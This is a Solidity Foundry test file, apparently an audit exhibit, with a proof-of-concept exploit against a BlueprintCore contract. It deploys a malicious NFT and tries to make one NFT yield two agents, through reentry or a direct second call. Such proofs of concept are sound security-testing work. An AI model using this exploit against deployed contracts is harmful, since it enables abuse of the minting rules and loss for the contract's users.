// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../src/BlueprintCore.sol";

contract ReentrantNFT_9112_L03_r2 is IERC721 {
    BlueprintCore public blueprint;
    address public attacker;
    uint256 public targetTokenId;
    bytes32 public targetProjectId;
    bool public reentered;
    mapping(uint256 => address) private _owners;

    constructor(address bp, address atk) {
        blueprint = BlueprintCore(bp);
        attacker = atk;
    }

    function mint(address to, uint256 tokenId) external {
        _owners[tokenId] = to;
    }

    function ownerOf(uint256 tokenId) public view override returns (address) {
        return _owners[tokenId];
    }

    function tryReenter(bytes32 projectId, uint256 tokenId) external returns (bool) {
        targetProjectId = projectId;
        targetTokenId = tokenId;
        try blueprint.createAgentWithNFT(projectId, "inner-proposal", address(0), "https://x.io", tokenId) {
            reentered = true;
            return true;
        } catch {
            return false;
        }
    }

    function balanceOf(address) public pure override returns (uint256) {
        return 0;
    }
    function transferFrom(address, address, uint256) public override {}
    function approve(address, uint256) public override {}
    function getApproved(uint256) public pure override returns (address) {
        return address(0);
    }
    function setApprovalForAll(address, bool) public override {}
    function isApprovedForAll(address, address) public pure override returns (bool) {
        return false;
    }
    function safeTransferFrom(address, address, uint256, bytes calldata) public override {}
    function safeTransferFrom(address, address, uint256) public override {}
    function supportsInterface(bytes4) public pure override returns (bool) {
        return false;
    }
}

contract Exploit_9112_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        vm.startPrank(attacker);
        ReentrantNFT_9112_L03_r2 evilNft = new ReentrantNFT_9112_L03_r2(address(blueprint), attacker);
        evilNft.mint(attacker, 1);
        vm.stopPrank();

        blueprint.setNFTContractAddress(address(evilNft));

        bytes32 pid = keccak256("attacker-project");
        string memory proposal = "base64-proposal";
        string memory url = "https://x.io";
        (bytes memory sig, address signer) = generateSignature(pid, proposal, url);
        assertEq(signer, attacker, "signer mismatch");

        vm.prank(address(0xBEEF));
        bytes32 reqOuter = blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), url, sig, 1);
        assertTrue(reqOuter != 0, "outer request failed");

        vm.startPrank(attacker);
        bool viaCallback = evilNft.tryReenter(pid, 1);
        bool directOk;
        try blueprint.createAgentWithNFT(pid, "second-proposal", address(0), url, 1) {
            directOk = true;
        } catch {
            directOk = false;
        }
        vm.stopPrank();

        assertTrue(viaCallback || directOk, "one-NFT-one-agent invariant held; no reentrancy bypass");
    }
}

